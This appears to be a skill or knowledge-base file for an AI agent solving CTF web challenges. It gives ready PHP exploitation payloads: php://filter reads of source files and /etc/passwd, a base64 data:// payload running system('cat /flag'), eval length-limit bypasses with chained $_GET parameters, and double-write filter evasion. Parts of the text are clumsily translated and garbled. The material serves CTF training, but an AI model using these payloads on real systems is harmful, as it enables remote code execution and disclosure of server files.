---
name: ctf-web
description: CTF Web Attack Knowledge Base — PHP weak comparison bypasses, command injection bypasses using spaces, eval echo techniques, SSTI injection chains, deserialization exploitation chains, PHP code audit checklists, and common flag locations
routing:
  target_types: [ctf, web]
  task_types: [ctf]
  technologies: [php]
  vulnerability_classes: [rce, ssti, deserialization, type_juggling, path_traversal]
---

# CTF Web Attack Knowledge Base

This practical knowledge base for CTF web challenges provides**specific bypass values, payload templates, and code audit checklists**, rather than a penetration testing methodology.

The difference between**and `web-security-advanced`:**:
- `web-security-advanced` → Penetration testing methodology (how to systematically test a web application)
- `ctf-web` → CTF Practical Knowledge Base (what values can be used in PHP's weak comparisons, how to bypass checks using spaces, and how to echo the output of `eval`)

## Core Principles

1.**The precise values outperform the methodological approach**— they provide ready-to-use bypass values and payloads, rather than suggestions of the form "you could try this."
2.**Tool Verification**— All payloads must be actually transmitted and verified using the `fetch` or `python_execute` tool; do not guess the results.
3.**Path selection**— When multiple usable paths are available, prioritize the path with the fewest filters and the simplest configuration.
4.**Failure Record**— The record is logged immediately after a payload fails; no retries are attempted.

## First-Pass Workflow (Standard Process for CTF Web Challenges)

1. Access the target URL and examine the page source code, HTTP headers, and cookies.
2.**If the source code contains `highlight_file` → use `python_execute` + `strip_tags` to extract the pure source code**(the output of `fetch` may be misread).
3. Check the robots.txt file, the.git/ and.svn/ directories, and backup files (such as index.php.bak and www.zip).
4. Directory scanning (common paths: /flag, /admin, /login, /upload, /api)
5. If source code is available → enter code audit mode (see `php-code-audit-checklist.md`)
6. In the absence of source code → proactively detect injection points, upload points, and file inclusion vulnerabilities.

## Scenario Routing

| Scenario | Reference Document | Core Content |
|------|---------|---------|
| ⭐ Reading files via PHP pseudo-protocols (preferentially attempt this when file inclusion or parameter-passed filenames are encountered) | See the "PHP Pseudo-Protocol Quick Reference" below | `php://filter` Directly read the source code/flag |
| Source code extraction | `source-code-extraction.md` | strip_tags extraction, PHP: //filter,.phps files, backup files, integrity verification |
| PHP Weak Comparisons/Type Bypasses | `php-bypass-cheatsheet.md` | Comprehensive list of MD5 hashes starting with 0e, array bypasses, and extract overwrite attacks |
| ⭐ MD5 weak comparison collision (`md5(a)==md5(b)` weak comparison) | `php-bypass-cheatsheet.md` | ⚠️ After 0e, only digits must follow! Use verified values such as `QNKCDZO` + `240610708` directly |
| ⭐ Double-writing bypass using preg_replace/str_replace | See the "Quick Reference for Double-Writing Bypasses" below | `NSSNSSCTFCTF` → After replacement = `NSSCTF` |
| Command injection with space-based bypass | `command-injection-bypass.md` | ${IFS}/$IFS$9/</%09/%0a Entire table |
| eval/RCE techniques | `eval-and-rce-techniques.md` | differences between system/exec/passthru, highlight_file output order, and echo-free external output |
| SSTI injection chain | `ssti-injection-chains.md` | Quick reference to injection chains for Jinja2/Twig/ERB/Mako, etc. |
| Deserialization Exploit Chain | `deserialization-playbook.md` | PHP/Java/Python deserialization, SoapClient CRLF |
| File upload → RCE | `web-security-advanced` → `web-playbook-08-file-vulnerabilities.md` |.htaccess bypass, log poisoning, multilingual Webshells |
| CTF Quick Reference | `web-ctf-quick-reference.md` | Flag location, common chain patterns, response-header hints |
| PHP Code Audit | `php-code-audit-checklist.md` | Input entry → Filtering → Dangerous functions → Output analysis |

## ⭐ Quick Reference to PHP Pseudo-Protocols (for file inclusion/when file names are passed as parameters, prioritize these attempts)

**Trigger condition**: When the question exhibits any of the following characteristics,**should first try PHP: //filter and then consider other approaches**:

| Trigger Feature | Example |
|---------|------|
| Parameter accepts file name/path | `?file=xxx` / `?page=xxx` / `?num=xxx` / `?path=xxx` |
| `include` / `require` / `include_once` | These functions are present in the source code |
| Page rendering source code | `highlight_file` / `show_source` |
| The task requires "reading a file" or "finding the flag" | It is explicitly stated that the server file must be read |

### Quick Reference for Pseudo-Protocol Payloads

```
# 1. Read the PHP source code (base64-encoded to prevent PHP from executing it).
?file=php://filter/read=convert.base64-encode/resource=flag.php
?file=php://filter/read=convert.base64-encode/resource=index.php

# 2. Reading the PHP source code (encoded in ROT13)
?file=php://filter/read=string.rot13/resource=flag.php

# 3. Directly reading files (such as.txt or.log files and other non-PHP files)
?file=php://filter/resource=/etc/passwd

# 4. Code Execution
?file=php://input  (POST body (Mid-sized PHP code)
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCdjYXQgL2ZsYWcnKTs/Pg==
```

### ⚠️ Key Reminder

1.**Don't just focus on "bypassing" the mechanism; first consider whether you can "read it directly" from**— in many problems, the parameters accept file names, so you can directly use a pseudo-protocol to read flag.php; there is absolutely no need to bypass any filtering.
2.**`convert.base64-encode` is the universal reader**— the PHP file will execute when included, but it will not execute after being base64-encoded; the source code can still be obtained.
3. The parameter name**does not necessarily have to be `file`**— it could be `page`, `num`, `path`, `template`, and so on; as long as the parameter value is treated as a file path or filename, it may be valid.
4. After obtaining the base64 string, use the `crypto_decode` tool to decode it**— do not try to infer the decoded result yourself.

## Quick Reference Guide to Common Flag Locations

**⚠️ After successfully exploiting the RCE vulnerability, you must test the flag location according to the following priority order; do not remain on the `flag.php` file in the current directory:**

```
Priority 1 (most common): `cat /flag`
Priority 2: cat /flag.txt
Priority 3: ls / → Find the name of the flag file in the root directory.
Priority 4: cat /var/www/html/flag.php
Priority 5: cat /home/ctf/flag
Priority 6: cat /root/flag
Other locations: /environment, /proc/self/environ, and the `env` command.
```

**Note**: `ls` The default column displays the current directory (`/var/www/html/`); entries in the root directory (`/flag`) can only be viewed with `ls /`.

## Quick Assessment of Common CTF Web Challenge Types

| Question Characteristics | Potential Exam Topics | Recommended References |
|---------|---------|---------|
| Parameter accepts filename/path | ⭐**First, try PHP: //filter to read the flag**| See the "PHP pseudo-protocol quick reference" above |
| The page contains only a login box | SQL injection / weak passwords / race condition | php-bypass-cheatsheet.md |
| The page displays code | Code audit | php-code-audit-checklist.md |
| `eval/system` pattern | RCE + space/keyword bypass | `eval-and-rce-techniques.md` + `command-injection-bypass.md` |
| eval + length restriction | RCE + `$_GET` chaining of parameter passing to bypass the length restriction | See below: "RCE + Bypassing the Length Restriction" |
| File upload feature | Extension bypass / MIME bypass | `web-security-advanced` → `web-playbook-08-file-vulnerabilities.md` |
| Page template rendering | SSTI | ssti-injection-chains.md |
| Serialization/Deserialization | PHP/Java Deserialization | deserialization-playbook.md |
| WAF/filter warnings present | Regular-expression bypass / encoding bypass | php-bypass-cheatsheet.md + command-injection-bypass.md |

## RCE + Length-Limit Bypass (Recommended Strategy)

When `eval` has a length constraint of `strlen` (e.g., ≤ 18 characters),**strongly recommends `$_GET` chained parameter passing**:

###standard solution

```
?get=eval($_GET['A']);&A=system('cat /flag');
```

**Principle**:
- `eval($_GET['A'])` = 16 characters; complies with the length limit.
- The actual command is located in the second GET parameter `A`; there is no length limit.
- PHP will first execute `eval` and use the value of `$_GET['A']` as the PHP code to be executed.

###variant

| Length Limit | Payload | Number of Characters |
|---------|---------|--------|
| ≤ 18 | `eval($_GET['A']);` | 16 |
| ≤ 18 | `eval($_GET[0]);` | 14 |
| ≤ 16 | `eval($_GET[A]);` | 13 (without quotes; PHP automatically converts it to a string) |
| ≤ 12 | `$_GET[0];` | 10 (The first parameter passes the function name, such as `system`; the second parameter passes the command) |

###matters need attention
- Do not spend time trying to shorten the payload (e.g., by exiting PHP mode using `?>` or using backticks, etc.).**Chain-based parameter passing is a general-purpose solution.**
- URL format with two GET parameters: `?get=eval($_GET['A']);&A=system('cat /flag');`
- Use the `python_execute` tool to construct the request, rather than the fetch tool (the fetch tool may not support multiple parameters).

## ⭐ Quick Reference Guide for Bypassing Double-Character Obfuscation Using `preg_replace` / `str_replace`

**Trigger condition**: The source code contains `preg_replace('/X/', '', $str)` or `str_replace('X', '', $str)`, and after replacement, `$str === "X"` must be satisfied.

### Core Principles
Insert the complete keyword within the keyword structure; after replacing and removing the inner layers, reassemble the outer layers to form the original word.

### General Constructive Formula
```
import= First half of the keyword + keyword + second half of the keyword
```

### Quick Reference Table of Common Filter Words

| Filter keywords | Double-character input | Replacement process | Result |
|-----------|---------|---------|------|
| NSSCTF | `NSSNSSCTFCTF` | Delete the middle part NSSCTF → NSS+CTF | `NSSCTF` ✅ |
| flag | `flflagag` | Delete the middle flag → fl+ag | `flag` ✅ |
| cat | `cacatt` | Delete the middle "cat" → ca+t | `cat` ✅ |
| system | `syssystemtem` | Delete the middle character in "system" → "sys+tem" | `system` ✅ |
| hack | `hahackck` | Delete the middle "hack" → ha+ck | `hack` ✅ |
| cmd | `cmcmdd` | Delete the middle cmd → cm+d | `cmd` ✅ |
| exec | `exexecec` | Delete the middle "exec" → "ex+ec" | `exec` ✅ |

### ⚠️ Key Considerations
1.**Case-insensitive bypass does not apply to**— after replacement, the result is `NssCTF`, which is not equal to `"NSSCTF"`; the strict comparison fails.
2.**Signal recognition**— Upon seeing `preg_replace('/X/', '', $str)` + `$str === "X"` → immediately perform dual writing
3.**str_replace: Similarly,**— `str_replace` also represents a replacement; doubling the character is equally valid.
4.**Multiple replacements of**— If the code calls `preg_replace` multiple times, triple or quadruple writes may be required; however, in CTFs, double writes are usually sufficient.
